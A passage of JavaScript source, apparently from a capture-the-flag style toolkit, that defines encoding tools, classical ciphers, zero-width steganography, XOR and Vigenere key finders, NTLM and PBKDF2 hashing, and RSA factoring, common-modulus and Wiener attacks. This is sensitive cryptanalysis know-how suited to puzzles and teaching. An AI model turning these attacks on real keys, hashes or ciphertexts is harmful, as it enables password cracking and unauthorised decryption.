    { id:"xxe", cat:"ENCODINGS+", name:"XXencode", desc:"Legacy ASCII XXencode.", fn:function(s){
      var b=toB(s),lines=["begin 644 data.bin"];
      for(var i=0;i<b.length;i+=45){
        var sl=b.slice(i,i+45),ln=XXA[sl.length];
        for(var j=0;j<sl.length;j+=3){
          var n=((sl[j]||0)<<16)|((sl[j+1]||0)<<8)|(sl[j+2]||0);
          ln+=XXA[(n>>>18)&63]+XXA[(n>>>12)&63]+XXA[(n>>>6)&63]+XXA[n&63];
        }
        lines.push(ln);
      }
      lines.push("+","end");
      return lines.join("\n");
    }},
    { id:"xxd", cat:"ENCODINGS+", name:"XXdecode", desc:"Decode legacy XXencoded text.", fn:function(s){
      var out=[];
      s.split(/\r?\n/).forEach(function(ln){
        if(!ln||/^begin\s/i.test(ln)||/^end$/i.test(ln.trim())||ln==="+")return;
        var len=XXA.indexOf(ln[0]);if(len<=0)return;
        var got=[];
        for(var i=1;i<ln.length&&got.length<len;i+=4){
          var a=Math.max(0,XXA.indexOf(ln[i])),b=Math.max(0,XXA.indexOf(ln[i+1]||"+"));
          var c=Math.max(0,XXA.indexOf(ln[i+2]||"+")),d=Math.max(0,XXA.indexOf(ln[i+3]||"+"));
          var v=(a<<18)|(b<<12)|(c<<6)|d;
          got.push((v>>>16)&255,(v>>>8)&255,v&255);
        }
        for(var j=0;j<len&&j<got.length;j++)out.push(got[j]);
      });
      return toS(new Uint8Array(out));
    }},
    { id:"punye", cat:"ENCODINGS+", name:"Punycode (xn--) Encode", desc:"RFC 3492 IDN Unicode to xn--.", fn:function(s){
      return s.trim().split(".").map(punyEncLabel).join(".");
    }},
    { id:"punyd", cat:"ENCODINGS+", name:"Punycode (xn--) Decode", desc:"RFC 3492 xn-- homograph domain decode.", fn:function(s){
      return s.trim().split(".").map(punyDecLabel).join(".");
    }},
    { id:"qpe", cat:"ENCODINGS+", name:"Quoted-Printable Encode", desc:"MIME =XX encoding with 76-col soft wraps.", fn:function(s){
      var b=toB(s),out="",col=0;
      function emit(tok,isEq){
        if(col+tok.length>75&&tok!=="\r\n"){out+="=\r\n";col=0;}
        out+=tok;col+=tok.length;
      }
      for(var i=0;i<b.length;i++){
        var x=b[i];
        if(x===13&&b[i+1]===10){out+="\r\n";col=0;i++;continue;}
        if(x===10){out+="\r\n";col=0;continue;}
        var nxt=b[i+1],eol=nxt===undefined||nxt===10||nxt===13;
        if((x>=33&&x<=126&&x!==61)||((x===32||x===9)&&!eol))emit(String.fromCharCode(x));
        else emit("="+("0"+x.toString(16)).slice(-2).toUpperCase(),true);
      }
      return out;
    }},
    { id:"b32xd", cat:"ENCODINGS+", name:"Base32Hex / Crockford Dec", desc:"Key: hex, crockford, or blank for both.", keyLabel:"Variant (blank=both, hex, crockford)", keyDef:"", fn:function(s,k){
      function dec(str,alph,crock){
        var c=str.trim().toUpperCase().replace(/[\s=]+/g,"");
        if(crock)c=c.replace(/-/g,"").replace(/O/g,"0").replace(/[IL]/g,"1");
        var bits="",o=[];
        for(var i=0;i<c.length;i++){var idx=alph.indexOf(c[i]);if(idx<0)throw new Error("Bad char: "+c[i]);bits+=("00000"+idx.toString(2)).slice(-5);}
        for(var j=0;j+8<=bits.length;j+=8)o.push(parseInt(bits.slice(j,j+8),2));
        return toS(new Uint8Array(o));
      }
      var m=(k||"").trim().toLowerCase();
      if(m==="hex")return dec(s,B32X,false);
      if(m==="crockford")return dec(s,CROCK,true);
      var out=[];
      try{out.push("Base32Hex : "+dec(s,B32X,false));}catch(e){out.push("Base32Hex : ("+e.message+")");}
      try{out.push("Crockford : "+dec(s,CROCK,true));}catch(e){out.push("Crockford : ("+e.message+")");}
      return out.join("\n");
    }},
    { id:"brae", cat:"ENCODINGS+", name:"Braille Unicode Encode", desc:"ASCII text to Grade-1 Braille dots.", fn:function(s){
      var out="",inNum=false;
      s.toLowerCase().split("").forEach(function(ch){
        if(ch>="0"&&ch<="9"){if(!inNum){out+="\u283c";inNum=true;}out+=BRAILLE[BDIG[Number(ch)]];}
        else{if(ch===" ")inNum=false;out+=BRAILLE[ch]||ch;}
      });
      return out;
    }},
    { id:"brad", cat:"ENCODINGS+", name:"Braille Unicode Decode", desc:"Unicode Braille (U+2800..3F) to text.", fn:function(s){
      var out="",num=false;
      Array.from(s).forEach(function(ch){
        if(ch==="\u283c"){num=true;return;}
        if(ch===" "||ch==="\u2800"){num=false;out+=" ";return;}
        var ch2=BRAILLE_R[ch];
        if(!ch2){out+=ch;return;}
        if(num){var di=BDIG.indexOf(ch2);if(di>=0){out+=di;return;}num=false;}
        out+=ch2;
      });
      return out;
    }},
    { id:"natoe", cat:"ENCODINGS+", name:"NATO Phonetic Encode", desc:"Spell text using ICAO radio alphabet.", fn:function(s){
      return s.toUpperCase().split("").map(function(c){return c===" "?"/":(NATO[c]||c);}).join(" ");
    }},
    { id:"natod", cat:"ENCODINGS+", name:"NATO Phonetic Decode", desc:"Alfa Bravo... back to plain text.", fn:function(s){
      return s.trim().split(/[\s,]+/).map(function(w){
        if(w==="/")return" ";
        var k=NATO_R[w.toLowerCase().replace(/[^a-z]/g,"")];
        return k||w;
      }).join("");
    }},
    { id:"t9d", cat:"ENCODINGS+", name:"SMS T9 Multi-Tap Decode", desc:"e.g. 44 33 555 555 666 -> HELLO.", fn:function(s){
      return s.trim().split(/(\s+|\/|-)/).map(function(t){
        if(!t||/^\s+$|-/.test(t))return"";
        if(t==="/")return" ";
        var m=t.match(/^([0-9])\1*$/);
        if(!m)return t;
        var grp=T9[m[1]];
        return grp[(t.length-1)%grp.length];
      }).join("");
    }},
    { id:"leet", cat:"ENCODINGS+", name:"LeetSpeak Enc / De-leet", desc:"Key: enc, dec, or blank for both.", keyLabel:"Mode (blank=both, enc, dec)", keyDef:"", fn:function(s,k){
      var encMap={a:"4",e:"3",i:"1",o:"0",s:"5",t:"7",b:"8",g:"9"};
      function enc(x){return x.replace(/[aeiostbg]/gi,function(c){return encMap[c.toLowerCase()]||c;});}
      function dec(x){
        return x.replace(/\|\/\|/g,"m").replace(/\\\/\\\//g,"w").replace(/\|\\\|/g,"n").replace(/\/\\\//g,"n")
          .replace(/\|-\|/g,"h").replace(/\|3/g,"b").replace(/\\\//g,"v").replace(/4|@/g,"a")
          .replace(/3/g,"e").replace(/1|!/g,"l").replace(/0/g,"o").replace(/5|\$/g,"s")
          .replace(/7|\+/g,"t").replace(/8/g,"b").replace(/9/g,"g");
      }
      var m=(k||"").trim().toLowerCase();
      if(m==="enc")return enc(s);
      if(m==="dec")return dec(s);
      return"ENCODED  : "+enc(s)+"\nDE-LEET  : "+dec(s);
    }},
    { id:"zwst", cat:"ENCODINGS+", name:"Zero-Width Stego Tool", desc:"Key: blank=inspect/decode, strip, or encode:SECRET.", keyLabel:"Action (inspect | strip | encode:SECRET)", keyDef:"", fn:function(s,k){
      var act=(k||"").trim();
      if(act.toLowerCase()==="strip")return s.replace(/[\u200B-\u200F\u202A-\u202E\u2060-\u206F\uFEFF\u180E]/g,"");
      if(/^encode:/i.test(act)){
        var sec=act.slice(7),bits="";
        toB(sec).forEach(function(b){bits+=("00000000"+b.toString(2)).slice(-8);});
        var zw=bits.replace(/0/g,"\u200B").replace(/1/g,"\u200C");
        return s.length?s[0]+zw+s.slice(1):zw;
      }
      var hits={},seq="",vis="";
      for(var i=0;i<s.length;i++){
        var c=s.charCodeAt(i);
        if(c===0x200B||c===0x200C||c===0x200D||c===0xFEFF||c===0x2060||c===0x180E){
          var tag="U+"+c.toString(16).toUpperCase();hits[tag]=(hits[tag]||0)+1;vis+="["+tag+"]";
          if(c===0x200B)seq+="0";else if(c===0x200C)seq+="1";
        }else vis+=s[i];
      }
      function decodeBits(bstr){
        var arr=[];for(var j=0;j+8<=bstr.length;j+=8)arr.push(parseInt(bstr.slice(j,j+8),2));
        return arr.length?toS(new Uint8Array(arr)):"(none)";
      }
      var keys=Object.keys(hits);
      if(!keys.length)return"No zero-width characters found.";
      var inv=seq.replace(/0/g,"x").replace(/1/g,"0").replace(/x/g,"1");
      return["COUNTS: "+keys.map(function(x){return x+"="+hits[x];}).join(", "),
        "BITS  : "+seq.length+" (200B=0, 200C=1)",
        "DEC A : "+decodeBits(seq),
        "DEC B : "+decodeBits(inv)+" (inverted)",
        "REVEAL: "+vis,
        "CLEAN : "+s.replace(/[\u200B-\u200F\u202A-\u202E\u2060-\u206F\uFEFF\u180E]/g,"")].join("\n");
    }},

    /* B. CLASSICAL & TRANSPOSITION CIPHERS (13-24) */
    { id:"colte", cat:"CIPHERS+", name:"Columnar Transposition Enc", desc:"Keyword-ordered column transposition.", keyLabel:"Keyword", keyDef:"ZEBRA", fn:function(s,k){
      var ord=colOrder(k),cols=ord.length,rows=Math.ceil(s.length/cols),out="";
      for(var oi=0;oi<cols;oi++){
        var c=ord[oi];
        for(var r=0;r<rows;r++){var idx=r*cols+c;if(idx<s.length)out+=s[idx];}
      }
      return out;
    }},
    { id:"coltd", cat:"CIPHERS+", name:"Columnar Transposition Dec", desc:"Exact ragged-row keyword column decrypt.", keyLabel:"Keyword", keyDef:"ZEBRA", fn:function(s,k){
      var ord=colOrder(k),cols=ord.length,n=s.length,full=Math.floor(n/cols),rem=n%cols,grid=[],pos=0;
      for(var r=0;r<full+(rem?1:0);r++)grid.push(new Array(cols).fill(""));
      for(var oi=0;oi<cols;oi++){
        var c=ord[oi],h=full+(c<rem?1:0);
        for(var rr=0;rr<h;rr++)grid[rr][c]=s[pos++];
      }
      return grid.map(function(row){return row.join("");}).join("");
    }},
    { id:"scyt", cat:"CIPHERS+", name:"Scytale Transposition", desc:"Key: diameter (prefix enc: or dec: optional).", keyLabel:"Diameter (e.g. 4, enc:4, dec:4)", keyDef:"4", fn:function(s,k){
      var raw=(k||"4").trim(),mode="both",d=4;
      var m=raw.match(/^(enc|dec):\s*(\d+)$/i);
      if(m){mode=m[1].toLowerCase();d=Math.max(2,parseInt(m[2],10));}else d=Math.max(2,parseInt(raw,10)||4);
      function enc(x){
        var c=Math.ceil(x.length/d),g=[];for(var r=0;r<d;r++)g.push([]);
        for(var i=0;i<x.length;i++)g[i%d].push(x[i]);
        return g.map(function(rw){return rw.join("");}).join("");
      }
      function dec(x){
        var n=x.length,full=Math.floor(n/d),rem=n%d,rows=[],p=0;
        for(var r=0;r<d;r++){var h=full+(r<rem?1:0);rows.push(x.slice(p,p+h));p+=h;}
        var o="",mx=full+(rem?1:0);
        for(var c=0;c<mx;c++)for(var rr=0;rr<d;rr++)if(c<rows[rr].length)o+=rows[rr][c];
        return o;
      }
      if(mode==="enc")return enc(s);
      if(mode==="dec")return dec(s);
      return"DECRYPT (d="+d+"): "+dec(s)+"\nENCRYPT (d="+d+"): "+enc(s);
    }},
    { id:"playe", cat:"CIPHERS+", name:"Playfair Encrypt (5x5)", desc:"Keyword 5x5 digraph cipher (J->I).", keyLabel:"Keyword", keyDef:"MONARCHY", fn:function(s,k){
      var sq=buildSquare(k,false),txt=s.toUpperCase().replace(/J/g,"I").replace(/[^A-Z]/g,""),pairs=[];
      for(var i=0;i<txt.length;i++){
        var a=txt[i],b=txt[i+1];
        if(!b){pairs.push([a,"X"]);break;}
        if(a===b)pairs.push([a,a==="X"?"Q":"X"]);else{pairs.push([a,b]);i++;}
      }
      var out=pairs.map(function(p){
        var i1=sq.indexOf(p[0]),i2=sq.indexOf(p[1]),r1=Math.floor(i1/5),c1=i1%5,r2=Math.floor(i2/5),c2=i2%5;
        if(r1===r2)return sq[r1*5+(c1+1)%5]+sq[r2*5+(c2+1)%5];
        if(c1===c2)return sq[((r1+1)%5)*5+c1]+sq[((r2+1)%5)*5+c2];
        return sq[r1*5+c2]+sq[r2*5+c1];
      }).join("");
      return out+"\n\nGRID:\n"+sq.match(/.{5}/g).join("\n");
    }},
    { id:"playd", cat:"CIPHERS+", name:"Playfair Decrypt (5x5)", desc:"Inverse 5x5 digraph cipher (J->I).", keyLabel:"Keyword", keyDef:"MONARCHY", fn:function(s,k){
      var sq=buildSquare(k,false),txt=s.toUpperCase().replace(/J/g,"I").replace(/[^A-Z]/g,""),out="";
      if(txt.length%2)throw new Error("Ciphertext needs even number of letters.");
      for(var i=0;i<txt.length;i+=2){
        var i1=sq.indexOf(txt[i]),i2=sq.indexOf(txt[i+1]),r1=Math.floor(i1/5),c1=i1%5,r2=Math.floor(i2/5),c2=i2%5;
        if(r1===r2)out+=sq[r1*5+(c1+4)%5]+sq[r2*5+(c2+4)%5];
        else if(c1===c2)out+=sq[((r1+4)%5)*5+c1]+sq[((r2+4)%5)*5+c2];
        else out+=sq[r1*5+c2]+sq[r2*5+c1];
      }
      return out+"\n\nGRID:\n"+sq.match(/.{5}/g).join("\n");
    }},
    { id:"beauf", cat:"CIPHERS+", name:"Beaufort Cipher", desc:"Reciprocal C = (K - P) mod 26.", keyLabel:"Key (letters)", keyDef:"KEY", fn:function(s,k){
      var ky=(k||"").toUpperCase().replace(/[^A-Z]/g,"");if(!ky)throw new Error("Enter letter key.");
      var ki=0;
      return s.replace(/[a-zA-Z]/g,function(ch){
        var c=ch.charCodeAt(0),bs=c>=97?97:65,kv=ky.charCodeAt(ki++%ky.length)-65;
        return String.fromCharCode(((kv-(c-bs)+26)%26)+bs);
      });
    }},
    { id:"autoe", cat:"CIPHERS+", name:"Autokey Encrypt", desc:"Running plaintext keystream Vigenere.", keyLabel:"Primer key", keyDef:"KEY", fn:function(s,k){
      var ks=(k||"").toUpperCase().replace(/[^A-Z]/g,"").split("");if(!ks.length)throw new Error("Enter primer key.");
      var ki=0;
      return s.replace(/[a-zA-Z]/g,function(ch){
        var c=ch.charCodeAt(0),bs=c>=97?97:65,pi=c-bs;
        var sh=ks[ki++].charCodeAt(0)-65;ks.push(String.fromCharCode(65+pi));
        return String.fromCharCode(((pi+sh)%26)+bs);
      });
    }},
    { id:"autod", cat:"CIPHERS+", name:"Autokey Decrypt", desc:"Decrypt running plaintext keystream.", keyLabel:"Primer key", keyDef:"KEY", fn:function(s,k){
      var ks=(k||"").toUpperCase().replace(/[^A-Z]/g,"").split("");if(!ks.length)throw new Error("Enter primer key.");
      var ki=0;
      return s.replace(/[a-zA-Z]/g,function(ch){
        var c=ch.charCodeAt(0),bs=c>=97?97:65,ci=c-bs;
        var sh=ks[ki++].charCodeAt(0)-65,pi=(ci-sh+26)%26;
        ks.push(String.fromCharCode(65+pi));
        return String.fromCharCode(pi+bs);
      });
    }},
    { id:"polye", cat:"CIPHERS+", name:"Polybius Square Encode", desc:"Letters to 11..55 coords (J->I).", keyLabel:"Optional keyword", keyDef:"", fn:function(s,k){
      var sq=buildSquare(k,false),out=[];
      s.toUpperCase().split("").forEach(function(ch){
        if(ch===" "){out.push("/");return;}
        var idx=sq.indexOf(ch==="J"?"I":ch);
        if(idx>=0)out.push(String(Math.floor(idx/5)+1)+String((idx%5)+1));
      });
      return out.join(" ");
    }},
    { id:"polyd", cat:"CIPHERS+", name:"Polybius Square Decode", desc:"11..55 digit pairs back to letters.", keyLabel:"Optional keyword", keyDef:"", fn:function(s,k){
      var sq=buildSquare(k,false),out="";
      s.trim().split(/(\s+|\/)/).forEach(function(tok){
        if(!tok||/^\s+$/.test(tok))return;
        if(tok==="/"){out+=" ";return;}
        var d=tok.replace(/[^1-5]/g,"");
        for(var i=0;i+1<d.length;i+=2)out+=sq[(Number(d[i])-1)*5+(Number(d[i+1])-1)];
      });
      return out;
    }},
    { id:"tape", cat:"CIPHERS+", name:"Tap Code (Knock) Encode", desc:"5x5 dot pairs (K merges with C).", keyLabel:"Optional keyword", keyDef:"", fn:function(s,k){
      var sq=buildSquare(k,true);
      return s.toUpperCase().split("").map(function(ch){
        if(ch===" ")return"/";
        var i=sq.indexOf(ch==="K"?"C":ch);if(i<0)return"";
        return ".".repeat(Math.floor(i/5)+1)+" "+".".repeat((i%5)+1);
      }).filter(Boolean).join("  ");
    }},
    { id:"tapd", cat:"CIPHERS+", name:"Tap Code (Knock) Decode", desc:"Dots or 1-5 digit pairs to letters.", keyLabel:"Optional keyword", keyDef:"", fn:function(s,k){
      var sq=buildSquare(k,true),raw=s.trim();
      if(/[.*]/.test(raw)){
        return raw.split("/").map(function(w){
          var grps=w.trim().match(/[.*]+/g)||[],o="";
          for(var i=0;i+1<grps.length;i+=2){
            var r=grps[i].length,c=grps[i+1].length;
            if(r>=1&&r<=5&&c>=1&&c<=5)o+=sq[(r-1)*5+(c-1)];
          }
          return o;
        }).join(" ");
      }
      var d=raw.replace(/[^1-5]/g,""),o="";
      for(var i=0;i+1<d.length;i+=2)o+=sq[(Number(d[i])-1)*5+(Number(d[i+1])-1)];
      return o;
    }},
    { id:"bife", cat:"CIPHERS+", name:"Bifid Cipher Encrypt", desc:"Fractional Polybius (key or key,period).", keyLabel:"Key or key,period", keyDef:"", fn:function(s,k){
      var parts=(k||"").split(","),sq=buildSquare(parts[0],false),txt=s.toUpperCase().replace(/J/g,"I").replace(/[^A-Z]/g,"");
      var per=parseInt(parts[1],10)||txt.length||1,out="";
      for(var i=0;i<txt.length;i+=per){
        var blk=txt.slice(i,i+per),rs=[],cs=[];
        for(var j=0;j<blk.length;j++){var ix=sq.indexOf(blk[j]);rs.push(Math.floor(ix/5));cs.push(ix%5);}
        var mix=rs.concat(cs);
        for(var m=0;m<mix.length;m+=2)out+=sq[mix[m]*5+mix[m+1]];
      }
      return out;
    }},
    { id:"bifd", cat:"CIPHERS+", name:"Bifid Cipher Decrypt", desc:"Decrypt fractional Polybius cipher.", keyLabel:"Key or key,period", keyDef:"", fn:function(s,k){
      var parts=(k||"").split(","),sq=buildSquare(parts[0],false),txt=s.toUpperCase().replace(/J/g,"I").replace(/[^A-Z]/g,"");
      var per=parseInt(parts[1],10)||txt.length||1,out="";
      for(var i=0;i<txt.length;i+=per){
        var blk=txt.slice(i,i+per),mix=[];
        for(var j=0;j<blk.length;j++){var ix=sq.indexOf(blk[j]);mix.push(Math.floor(ix/5),ix%5);}
        var half=blk.length;
        for(var m=0;m<half;m++)out+=sq[mix[m]*5+mix[m+half]];
      }
      return out;
    }},
    { id:"submap", cat:"CIPHERS+", name:"Substitution Cipher Mapper", desc:"Key: pairs like X=E Q=T or 26-letter alphabet.", keyLabel:"Map (e.g. X=E Q=T or QWERTY...)", keyDef:"X=E Q=T", fn:function(s,k){
      var mp={},raw=(k||"").trim().toUpperCase();
      if(/^[A-Z]{26}$/.test(raw)){
        for(var i=0;i<26;i++)mp[raw[i]]=String.fromCharCode(65+i);
      }else{
        (raw.match(/[A-Z]\s*=\s*[A-Z]/g)||[]).forEach(function(p){mp[p[0]]=p[p.length-1];});
      }
      var res=s.replace(/[a-zA-Z]/g,function(ch){
        var u=ch.toUpperCase();
        return mp[u]?(ch===u?mp[u]:mp[u].toLowerCase()):ch;
      });
      var pairs=Object.keys(mp).sort().map(function(c){return c+"->"+mp[c];}).join("  ");
      return res+"\n\nMAPPED ("+Object.keys(mp).length+"/26): "+(pairs||"(none)");
    }},
    { id:"vigkl", cat:"CIPHERS+", name:"Vigenere Key-Length Finder", desc:"Kasiski trigram GCD + Friedman IoC + key guess.", fn:function(s){
      var L=s.toUpperCase().replace(/[^A-Z]/g,"");if(L.length<12)throw new Error("Need at least 12 letters.");
      var pos={},gcds={};
      for(var i=0;i+3<=L.length;i++){
        var tg=L.slice(i,i+3);
        if(pos[tg]!==undefined){
          var dist=i-pos[tg];
          for(var d=2;d<=20;d++)if(dist%d===0)gcds[d]=(gcds[d]||0)+1;
        }else pos[tg]=i;
      }
      var rows=[];
      for(var kl=1;kl<=Math.min(20,Math.floor(L.length/3));kl++){
        var sumIoc=0,guess="";
        for(var col=0;col<kl;col++){
          var sub="",f=new Array(26).fill(0);
          for(var j=col;j<L.length;j+=kl){sub+=L[j];f[L.charCodeAt(j)-65]++;}
          var sc=0;for(var a=0;a<26;a++)sc+=f[a]*(f[a]-1);
          sumIoc+=sub.length>1?sc/(sub.length*(sub.length-1)):0;
          var bestSh=0,bestChi=1e9;
          for(var sh=0;sh<26;sh++){
            var dec=sub.replace(/[A-Z]/g,function(c){return String.fromCharCode(((c.charCodeAt(0)-65-sh+26)%26)+65);});
            var ch2=chi2Eng(dec);if(ch2<bestChi){bestChi=ch2;bestSh=sh;}
          }
          guess+=String.fromCharCode(65+bestSh);
        }
        var avg=sumIoc/kl;
        rows.push({kl:kl,ioc:avg,kas:gcds[kl]||0,key:guess,score:Math.abs(avg-0.0667)-((gcds[kl]||0)*0.0005)});
      }
      rows.sort(function(a,b){return a.score-b.score;});
      return"Letters: "+L.length+"\nTop Vigenere Key-Length Estimates:\n\n"+rows.slice(0,8).map(function(r){
        return"len="+(" "+r.kl).slice(-2)+"  IoC="+r.ioc.toFixed(4)+"  KasiskiHits="+(" "+r.kas).slice(-2)+"  guess="+r.key;
      }).join("\n");
    }},
    { id:"xorkl", cat:"CIPHERS+", name:"Repeating-XOR Key Finder", desc:"Normalized Hamming distance (hex or b64:...).", fn:function(s){
      var raw=s.trim(),ib=/^b64:/i.test(raw)?b64d(raw.slice(4)):(/^[0-9a-fA-F\s:]+$/.test(raw)&&raw.replace(/[\s:]/g,"").length%2===0?hex2b(raw):toB(raw));
      if(ib.length<12)throw new Error("Need >=12 bytes of ciphertext.");
      function ham(a,b){var x=a^b,c=0;while(x){c+=x&1;x>>=1;}return c;}
      var cands=[];
      for(var kl=2;kl<=Math.min(40,Math.floor(ib.length/3));kl++){
        var blocks=Math.min(6,Math.floor(ib.length/kl)-1);if(blocks<1)continue;
        var sum=0;
        for(var bl=0;bl<blocks;bl++)for(var i=0;i<kl;i++)sum+=ham(ib[bl*kl+i],ib[(bl+1)*kl+i]);
        cands.push({kl:kl,norm:sum/(blocks*kl)});
      }
      cands.sort(function(a,b){return a.norm-b.norm;});
      function guessKey(kl){
        var kb=new Uint8Array(kl);
        for(var col=0;col<kl;col++){
          var bestK=0,bestSc=-1e9;
          for(var k=0;k<256;k++){
            var sc=0;
            for(var j=col;j<ib.length;j+=kl){
              var v=ib[j]^k;
              if(v>=32&&v<=126){sc+=2;if("etaoinshrdluETAOINSHRD L U_0123456789{}".indexOf(String.fromCharCode(v))>=0)sc+=3;}
              else sc-=8;
            }
            if(sc>bestSc){bestSc=sc;bestK=k;}
          }
          kb[col]=bestK;
        }
        return kb;
      }
      var lines=["Bytes: "+ib.length,"Top key lengths by Hamming distance:"];
      cands.slice(0,5).forEach(function(c){
        var kb=guessKey(c.kl),dec=new Uint8Array(Math.min(90,ib.length));
        for(var i=0;i<dec.length;i++)dec[i]=ib[i]^kb[i%c.kl];
        var preview=Array.from(dec,function(x){return(x>=32&&x<=126)?String.fromCharCode(x):".";}).join("");
        var keyTxt=Array.from(kb,function(x){return(x>=32&&x<=126)?String.fromCharCode(x):".";}).join("");
        lines.push("\nlen="+c.kl+"  dist="+c.norm.toFixed(3)+"  keyHex="+b2hex(kb)+"  keyTxt=\""+keyTxt+"\"\n  preview: "+preview);
      });
      return lines.join("\n");
    }},
    { id:"qwerty", cat:"CIPHERS+", name:"QWERTY Keyboard Shift", desc:"Key: -2, -1, +1, +2, or blank for all.", keyLabel:"Shift (blank=all, e.g. -1 or +1)", keyDef:"", fn:function(s,k){
      var rows=["`1234567890-=","~!@#$%^&*()_+","qwertyuiop[]\\","QWERTYUIOP{}|","asdfghjkl;'","ASDFGHJKL:\"","zxcvbnm,./","ZXCVBNM<>?"];
      function sh(txt,n){
        return txt.split("").map(function(c){
          for(var r=0;r<rows.length;r++){
            var idx=rows[r].indexOf(c);
            if(idx>=0)return rows[r][(idx+n+rows[r].length)%rows[r].length];
          }
          return c;
        }).join("");
      }
      var v=(k||"").trim();
      if(v)return sh(s,parseInt(v,10)||0);
      return[-2,-1,1,2].map(function(n){return(n>0?"+":"")+n+": "+sh(s,n);}).join("\n");
    }},

    /* C. MODERN CRYPTO, MATH & HASH LAB (25-36) */
    { id:"sha512", cat:"CRYPTO+", name:"SHA-384 & SHA-512 Hash", desc:"Pure-JS FIPS 180-4 (offline BigInt).", fn:function(s){
      var b=toB(s);
      return"SHA-384:\n"+sha512Run(b,true)+"\n\nSHA-512:\n"+sha512Run(b,false);
    }},
    { id:"ntlm", cat:"CRYPTO+", name:"NTLM Hash (MD4 UTF-16LE)", desc:"Pure-JS Windows NTLM + raw UTF-8 MD4.", fn:function(s){
      var u16=new Uint8Array(s.length*2);
      for(var i=0;i<s.length;i++){var c=s.charCodeAt(i);u16[i*2]=c&255;u16[i*2+1]=(c>>8)&255;}
      return"NTLM (MD4 UTF-16LE) : "+md4Hex(u16)+"\nMD4 (raw UTF-8)     : "+md4Hex(toB(s));
    }},
    { id:"pbkdf2", cat:"CRYPTO+", name:"PBKDF2-SHA256 / Salted Hash", desc:"Key: salt,iterations,dkLen (max 50000 iters).", keyLabel:"salt,iterations,dkLen", keyDef:"salt,1000,32", fn:function(s,k){
      var p=(k||"salt,1000,32").split(","),salt=p[0]||"",iters=Math.max(1,Math.min(50000,parseInt(p[1],10)||1000)),dk=Math.max(1,Math.min(64,parseInt(p[2],10)||32));
      var pb=toB(s),sb=toB(salt),blocks=Math.ceil(dk/32),out=[];
      for(var bi=1;bi<=blocks;bi++){
        var sb4=new Uint8Array(sb.length+4);sb4.set(sb);
        sb4[sb.length]=(bi>>>24)&255;sb4[sb.length+1]=(bi>>>16)&255;sb4[sb.length+2]=(bi>>>8)&255;sb4[sb.length+3]=bi&255;
        var u=hmac256B(pb,sb4),t=u.slice();
        for(var j=1;j<iters;j++){u=hmac256B(pb,u);for(var x=0;x<32;x++)t[x]^=u[x];}
        for(var y=0;y<32&&out.length<dk;y++)out.push(t[y]);
      }
      return["PBKDF2-HMAC-SHA256 ("+iters+" iters, "+dk+"B): "+b2hex(new Uint8Array(out)),
        "SHA256(pass+salt) : "+b2hex(sha256B(toB(s+salt))),
        "SHA256(salt+pass) : "+b2hex(sha256B(toB(salt+s)))].join("\n");
    }},
    { id:"rsafac", cat:"CRYPTO+", name:"RSA Weak-Modulus Factorizer", desc:"Lines: n=, optional e=65537, c=. Trial + Fermat + Pollard Rho.", fn:function(s){
      var v={};s.split(/\r?\n/).forEach(function(ln){var m=ln.match(/^\s*([nec])\s*[:=]\s*([0-9a-fx]+)\s*$/i);if(m)v[m[1].toLowerCase()]=parseBI(m[2]);});
      if(!v.n)throw new Error("Provide n=<number> (plus optional e=, c=).");
      var n=v.n,p=0n,method="";
      var a=bigSqrt(n);if(a*a<n)a++;
      for(var fi=0;fi<100000;fi++){
        var b2=a*a-n,b=bigSqrt(b2);
        if(b*b===b2&&a-b>1n){p=a-b;method="Fermat ("+fi+" steps)";break;}
        a++;
      }
      if(!p){
        var fac=factorBI(n,250000),ks=Object.keys(fac.map);
        if(ks.length){
          var lines=["Factors found (Trial/Pollard Rho):"];
          ks.forEach(function(k){lines.push("  "+k+(fac.map[k]>1?" ^ "+fac.map[k]:""));});
          if(fac.rem.length)lines.push("Unfactored remainder: "+fac.rem.join(", "));
          if(fac.rem.length===0&&v.c){
            var phi=1n;ks.forEach(function(k){var pk=BigInt(k);phi*=(pk-1n)*(pk**BigInt(fac.map[k]-1));});
            var d=modInvBI(v.e||65537n,phi),m=modPowBI(v.c,d,n);
            lines.push("phi = "+phi,"d   = "+d,"m   = "+m,"txt = "+biToText(m));
          }
          return lines.join("\n");
        }
        return"Could not factor n within offline browser budget (try sage/factordb/yafu).";
      }
      var q=n/p,out=["Method: "+method,"p = "+p,"q = "+q];
      if(v.c){
        var phi2=(p-1n)*(q-1n),d2=modInvBI(v.e||65537n,phi2),m2=modPowBI(v.c,d2,n);
        out.push("phi = "+phi2,"d   = "+d2,"m   = "+m2,"txt = "+biToText(m2));
      }
      return out.join("\n");
    }},
    { id:"rsawien", cat:"CRYPTO+", name:"RSA Common Mod / Wiener", desc:"Common mod: n,e1,e2,c1,c2 | Wiener: n,e[,c]", fn:function(s){
      var v={};s.split(/\r?\n/).forEach(function(ln){var m=ln.match(/^\s*([a-z0-9]+)\s*[:=]\s*([0-9a-fx]+)\s*$/i);if(m)v[m[1].toLowerCase()]=parseBI(m[2]);});
      if(v.n&&v.e1&&v.e2&&v.c1&&v.c2){
        var g=egcdBI(v.e1,v.e2);if(g.g!==1n)throw new Error("gcd(e1,e2) = "+g.g+" (need 1).");
        var p1=g.x<0n?modPowBI(modInvBI(v.c1,v.n),-g.x,v.n):modPowBI(v.c1,g.x,v.n);
        var p2=g.y<0n?modPowBI(modInvBI(v.c2,v.n),-g.y,v.n):modPowBI(v.c2,g.y,v.n);
        var m=(p1*p2)%v.n;
        return"COMMON MODULUS ATTACK\ns1="+g.x+" s2="+g.y+"\nm = "+m+"\ntxt = "+biToText(m);
      }
      if(v.n&&v.e){
        var a0=v.e,b0=v.n,cf=[];
        for(var i=0;i<2000&&b0!==0n;i++){var q=a0/b0,r=a0%b0;cf.push(q);a0=b0;b0=r;}
        var p0=0n,p1=1n,q0=1n,q1=0n;
        for(var j=0;j<cf.length;j++){
          var pk=cf[j]*p1+p0,qk=cf[j]*q1+q0;p0=p1;p1=pk;q0=q1;q1=qk;
          if(pk===0n||qk===0n)continue;
          if(((v.e*qk-1n)%pk)!==0n)continue;
          var phi=(v.e*qk-1n)/pk,sum=v.n-phi+1n,disc=sum*sum-4n*v.n;
          if(disc<0n)continue;
          var sq=bigSqrt(disc);
          if(sq*sq===disc&&((sum+sq)&1n)===0n){
            var rp=(sum+sq)>>1n,rq=(sum-sq)>>1n;
            if(rp*rq===v.n){
              var res=["WIENER ATTACK SUCCESS!","d = "+qk,"p = "+rp,"q = "+rq];
              if(v.c){var ms=modPowBI(v.c,qk,v.n);res.push("m = "+ms,"txt = "+biToText(ms));}
              return res.join("\n");
            }
          }
        }
        return"Wiener attack did not find a small d for given (n, e).";
      }
